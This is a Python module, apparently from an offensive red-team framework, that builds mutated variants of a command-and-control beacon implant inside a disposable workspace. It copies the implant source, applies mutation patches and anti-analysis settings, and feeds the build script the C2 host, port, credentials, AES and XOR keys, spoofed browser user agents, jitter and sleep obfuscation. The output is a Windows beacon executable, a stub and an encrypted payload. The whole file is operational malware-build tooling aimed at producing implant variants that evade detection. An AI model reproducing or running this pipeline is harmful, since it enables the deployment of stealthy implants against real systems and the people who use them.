"""Disposable sandbox builder for mutated beacon candidates."""

from __future__ import annotations

import hashlib
import json
import os
import re
import shutil
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from core.network import is_unspecified_bind
from core.safe_exec import safe_run_argv
from modules.beacon_mutation.recipes import (
    LINUX_TARGET,
    TARGET_BEACON,
    BeaconMutationRecipe,
    RecipeStore,
    apply_patches,
    inject_build_nonce,
    render_recipe,
)

SOURCE_FILES = (
    "gen_beacon.sh",
    "build.sh",
    "Makefile",
    "aes.c",
    "aes.h",
    "beacon.c",
    "beacon.h",
    "cJSON.c",
    "cJSON.h",
    "COFFLoader3.c",
    "COFFLoader.h",
)
SOURCE_DIRS = ("bof", "lb2")
BEACON_REL = Path("external") / ".exploit" / "beacon"
BLACKSANDBEACON_REL = Path("external") / ".exploit" / "blacksandbeacon"
DEFAULT_CLIENT_ID = "lazyown_auto"
DEFAULT_USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
)


class SandboxError(RuntimeError):
    """Base error for sandbox preparation and build failures."""


class SandboxBuildError(SandboxError):
    """Raised when a candidate build fails or misses artefacts."""


@dataclass(frozen=True)
class CandidateArtifacts:
    """Paths and provenance for one compiled candidate."""

    candidate_id: str
    recipe_id: str
    seed: str
    nonce: str
    workspace: Path
    source_dir: Path
    artifacts_dir: Path
    beacon_path: Path
    stub_path: Path | None
    encrypted_path: Path | None
    config_path: Path | None
    client_id: str
    output_name: str
    source_hashes: dict[str, str]
    build_returncode: int = 0
    build_log: str = ""
    poll_interval_s: float = 12.0
    platform: str = "windows"
    target: str = TARGET_BEACON
    build_metadata: dict[str, Any] = field(default_factory=dict)

    def hashes(self) -> dict[str, str]:
        """Return SHA-256 digests of the staged candidate artefacts."""
        if self.platform == "linux":
            return {
                "beacon": _sha256(self.beacon_path),
                "config.json": _sha256(self.config_path) if self.config_path else "",
            }
        return {
            "beacon.exe": _sha256(self.beacon_path),
            "stub.exe": _sha256(self.stub_path) if self.stub_path else "",
            "beacon_windows.enc": _sha256(self.encrypted_path) if self.encrypted_path else "",
            "implant_config_windows.json": _sha256(self.config_path) if self.config_path else "",
        }


def _sha256(path: Path) -> str:
    digest = hashlib.sha256()
    try:
        with path.open("rb") as handle:
            for chunk in iter(lambda: handle.read(1024 * 1024), b""):
                digest.update(chunk)
    except OSError:
        return ""
    return digest.hexdigest()


def _copy_source(live_beacon: Path, target_beacon: Path) -> None:
    target_beacon.mkdir(parents=True, exist_ok=True)
    for name in SOURCE_FILES:
        source = live_beacon / name
        if not source.is_file():
            raise SandboxError(f"beacon source file missing: {name}")
        shutil.copy2(source, target_beacon / name)
    for directory in SOURCE_DIRS:
        source_dir = live_beacon / directory
        if source_dir.is_dir():
            shutil.copytree(source_dir, target_beacon / directory, dirs_exist_ok=True, symlinks=False)
    os.chmod(target_beacon / "gen_beacon.sh", 0o755)  # nosec B103 - sandbox launcher must be executable
    if (target_beacon / "build.sh").is_file():
        os.chmod(target_beacon / "build.sh", 0o755)  # nosec B103 - sandbox launcher must be executable


def _copy_state(live_sessions: Path, workspace: Path, payload: dict[str, Any]) -> None:
    sandbox_sessions = workspace / "sessions"
    sandbox_sessions.mkdir(parents=True, exist_ok=True)
    key_name = "key.aes"
    for candidate in (live_sessions / key_name, Path.cwd() / "sessions" / key_name):
        if candidate.is_file():
            shutil.copy2(candidate, sandbox_sessions / key_name)
            break
    credentials = live_sessions.parent / ".c2_credentials.txt"
    for candidate in (credentials, Path.cwd() / ".c2_credentials.txt"):
        if candidate.is_file():
            target = workspace / ".c2_credentials.txt"
            shutil.copy2(candidate, target)
            os.chmod(target, 0o600)
            break
    (workspace / "payload.json").write_text(json.dumps(payload, indent=2), encoding="utf-8")


class SandboxBuilder:
    """Build one candidate from a recipe inside an isolated workspace."""

    def __init__(
        self,
        live_root: Path | None = None,
        *,
        store: RecipeStore | None = None,
        build_timeout_s: float = 900.0,
    ) -> None:
        self.live_root = Path(live_root or Path(__file__).resolve().parents[2])
        self.store = store or RecipeStore()
        self.build_timeout_s = float(build_timeout_s)

    def prepare(
        self,
        recipe: BeaconMutationRecipe,
        payload: dict[str, Any],
        sessions_dir: Path,
        run_id: str,
        candidate_id: str,
        seed: str | None = None,
    ) -> CandidateArtifacts:
        """Create the sandbox, apply the recipe and compile the candidate.

        Args:
            recipe: Validated mutation recipe.
            payload: Live payload mapping (copied, never written back).
            sessions_dir: Live sessions directory holding C2 state keys.
            run_id: Mutation run identifier.
            candidate_id: Candidate identifier inside the run.
            seed: Optional hex seed override.

        Returns:
            Compiled candidate artifact paths and provenance.

        Raises:
            SandboxError: On setup errors.
            SandboxBuildError: When compilation fails or artefacts are missing.
            RecipeValidationError: On invalid recipe application.
        """
        if recipe.target == LINUX_TARGET:
            from modules.beacon_mutation.sandbox_linux import prepare_linux_candidate

            return prepare_linux_candidate(
                self,
                recipe,
                payload,
                Path(sessions_dir),
                run_id,
                candidate_id,
                seed=seed,
            )
        rendered = render_recipe(recipe, seed=seed)
        safe_run = re.sub(r"[^A-Za-z0-9_.-]", "_", str(run_id or "run"))
        safe_cand = re.sub(r"[^A-Za-z0-9_.-]", "_", str(candidate_id or "cand"))
        workspace = (self.store.work_dir / safe_run / safe_cand).resolve()
        if workspace.exists():
            shutil.rmtree(workspace, ignore_errors=True)
        workspace.mkdir(parents=True, exist_ok=True)
        try:
            os.chmod(workspace, 0o700)
        except OSError:
            pass
        source_dir = workspace / BEACON_REL
        artifacts_dir = workspace / "artifacts"
        artifacts_dir.mkdir(parents=True, exist_ok=True)
        live_beacon = self.live_root / BEACON_REL
        if not live_beacon.is_dir():
            raise SandboxError(f"beacon source tree missing: {live_beacon}")
        _copy_source(live_beacon, source_dir)
        merged_payload = dict(payload)
        anti_analysis = dict(merged_payload.get("anti_analysis") or {})
        anti_analysis.update(recipe.params.get("anti_analysis") or {})
        if anti_analysis:
            merged_payload["anti_analysis"] = anti_analysis
        _copy_state(Path(sessions_dir), workspace, merged_payload)
        apply_patches(source_dir, recipe.patches)
        inject_build_nonce(source_dir, rendered.nonce)
        client_id = self._client_id(payload, rendered.params)
        output_name = str(rendered.params.get("output_name") or "beacon.exe")
        args = self._build_args(payload, rendered.params, workspace, client_id, output_name, Path(sessions_dir))
        env = {
            **rendered.env,
            "LAZYOWN_AUTO_CRYPTO": "0",
            "NO_PROXY": "*",
            "no_proxy": "*",
            "STAGE_PORT": str(payload.get("http_port", 8080) or 8080),
        }
        for key, value in list(env.items()):
            if value is None:
                env[key] = ""
        try:
            completed = safe_run_argv(
                ["bash", "gen_beacon.sh", *args],
                timeout=self.build_timeout_s,
                extra_env=env,
                cwd=str(source_dir),
                check=False,
            )
        except Exception as exc:
            raise SandboxBuildError(f"candidate build could not start: {exc}") from exc
        log = ((completed.stdout or "") + "\n" + (completed.stderr or ""))[-8000:]
        if completed.returncode != 0:
            raise SandboxBuildError(f"candidate build failed with exit {completed.returncode}: {log[-600:]}")
        beacon = source_dir / output_name
        stub = source_dir / "stub.exe"
        encrypted = source_dir / "beacon.enc"
        config = source_dir / f"implant_config_{client_id}.json"
        if not config.is_file():
            config = source_dir / "implant_config_windows.json"
        for artefact in (beacon, stub, encrypted, config):
            if not artefact.is_file() or artefact.stat().st_size <= 0:
                raise SandboxBuildError(f"candidate build produced no {artefact.name}")
        staged_beacon = artifacts_dir / "beacon.exe"
        staged_stub = artifacts_dir / "stub.exe"
        staged_enc = artifacts_dir / "beacon_windows.enc"
        staged_config = artifacts_dir / "implant_config_windows.json"
        shutil.copy2(beacon, staged_beacon)
        shutil.copy2(stub, staged_stub)
        shutil.copy2(encrypted, staged_enc)
        shutil.copy2(config, staged_config)
        source_hashes = {
            "recipe": rendered.recipe.digest(),
            "beacon.c": _sha256(source_dir / "beacon.c"),
            "stub.c": _sha256(source_dir / "stub.c"),
            "gen_beacon.sh": _sha256(source_dir / "gen_beacon.sh"),
        }
        sleep_ms = int(rendered.params.get("sleep_base_ms", int(payload.get("sleep", 6) or 6) * 1000) or 6000)
        max_jitter = int(rendered.params.get("max_jitter_pct", 60) or 60)
        poll_interval = max(10.0, min(45.0, (sleep_ms / 1000.0) * (1.0 + max_jitter / 100.0) + 3.0))
        return CandidateArtifacts(
            candidate_id=candidate_id,
            recipe_id=recipe.id,
            seed=rendered.seed,
            nonce=rendered.nonce,
            workspace=workspace,
            source_dir=source_dir,
            artifacts_dir=artifacts_dir,
            beacon_path=staged_beacon,
            stub_path=staged_stub,
            encrypted_path=staged_enc,
            config_path=staged_config,
            client_id=client_id,
            output_name=output_name,
            source_hashes=source_hashes,
            build_returncode=completed.returncode,
            build_log=log,
            poll_interval_s=poll_interval,
        )

    def _client_id(self, payload: dict[str, Any], params: dict[str, Any]) -> str:
        base = str(payload.get("beacon_client_id", "") or DEFAULT_CLIENT_ID).strip() or DEFAULT_CLIENT_ID
        suffix = str(params.get("client_id_suffix", "") or "").strip()
        if suffix:
            base = f"{base}_{suffix}"
        base = re.sub(r"[^A-Za-z0-9_]", "_", base)[:48]
        return base or DEFAULT_CLIENT_ID

    def _build_args(
        self,
        payload: dict[str, Any],
        params: dict[str, Any],
        workspace: Path,
        client_id: str,
        output_name: str,
        sessions_dir: Path | None = None,
    ) -> list[str]:
        host = str(payload.get("c2_bind_address", "") or "").strip()
        if is_unspecified_bind(host):
            host = str(payload.get("lhost", "127.0.0.1") or "127.0.0.1")
        c2_port = str(payload.get("c2_port", 4444) or 4444)
        route = str(params.get("malleable_route") or payload.get("c2_malleable_route") or "/")
        user, password = self._credentials(workspace, payload)
        aes_key = self._aes_key(workspace)
        server_pubkey = str(payload.get("server_pubkey") or "").strip()
        if not server_pubkey:
            try:
                from modules.lazybeacon_server import server_identity_for_config

                server_dir = str(sessions_dir or (Path.cwd() / "sessions"))
                server_pubkey = server_identity_for_config({"SESSIONS_DIR": server_dir}).public_hex()
            except Exception:
                server_pubkey = ""
        args = [
            "--c2-host",
            host,
            "--c2-port",
            c2_port,
            "--url",
            f"https://{host}:{c2_port}",
            "--maleable",
            route,
            "--client-id",
            client_id,
            "--c2-user",
            user,
            "--c2-pass",
            password,
            "--aes-key",
            aes_key,
            "--output",
            output_name,
            "--key",
            str(params.get("xor_key_hex") or payload.get("xor_key_hex") or "0x33"),
            "--user-agent",
            str(params.get("user_agent") or payload.get("user_agent") or DEFAULT_USER_AGENT),
            "--user-agent1",
            str(
                params.get("user_agent_1")
                or params.get("user_agent")
                or payload.get("user_agent")
                or DEFAULT_USER_AGENT
            ),
            "--user-agent2",
            str(
                params.get("user_agent_2")
                or params.get("user_agent")
                or payload.get("user_agent")
                or DEFAULT_USER_AGENT
            ),
            "--user-agent3",
            str(
                params.get("user_agent_3")
                or params.get("user_agent")
                or payload.get("user_agent")
                or DEFAULT_USER_AGENT
            ),
            "--server-pubkey",
            server_pubkey,
        ]
        if "sleep_base_ms" in params:
            args.extend(["--sleep-base", str(params["sleep_base_ms"])])
        if "min_jitter_pct" in params:
            args.extend(["--min-jitter", str(params["min_jitter_pct"])])
        if "max_jitter_pct" in params:
            args.extend(["--max-jitter", str(params["max_jitter_pct"])])
        if params.get("sleep_obfuscation"):
            args.extend(["--sleep-obfuscation", str(params["sleep_obfuscation"])])
        return args

    def _credentials(self, workspace: Path, payload: dict[str, Any]) -> tuple[str, str]:
        from modules.c2_credentials import resolve_credentials

        user, password = resolve_credentials(payload, workspace / ".c2_credentials.txt")
        if not user or not password:
            raise SandboxError("C2 credentials missing for sandbox build")
        return user, password

    def _aes_key(self, workspace: Path) -> str:
        key_path = workspace / "sessions" / "key.aes"
        try:
            raw = key_path.read_bytes().strip()
        except OSError as exc:
            raise SandboxError("sessions/key.aes missing for sandbox build") from exc
        if not raw:
            raise SandboxError("sessions/key.aes is empty")
        text = raw.decode("ascii", errors="ignore").strip()
        if re.fullmatch(r"[0-9a-fA-F]{32,128}", text):
            return text
        return raw.hex()


__all__ = [
    "CandidateArtifacts",
    "SandboxBuilder",
    "SandboxBuildError",
    "SandboxError",
]
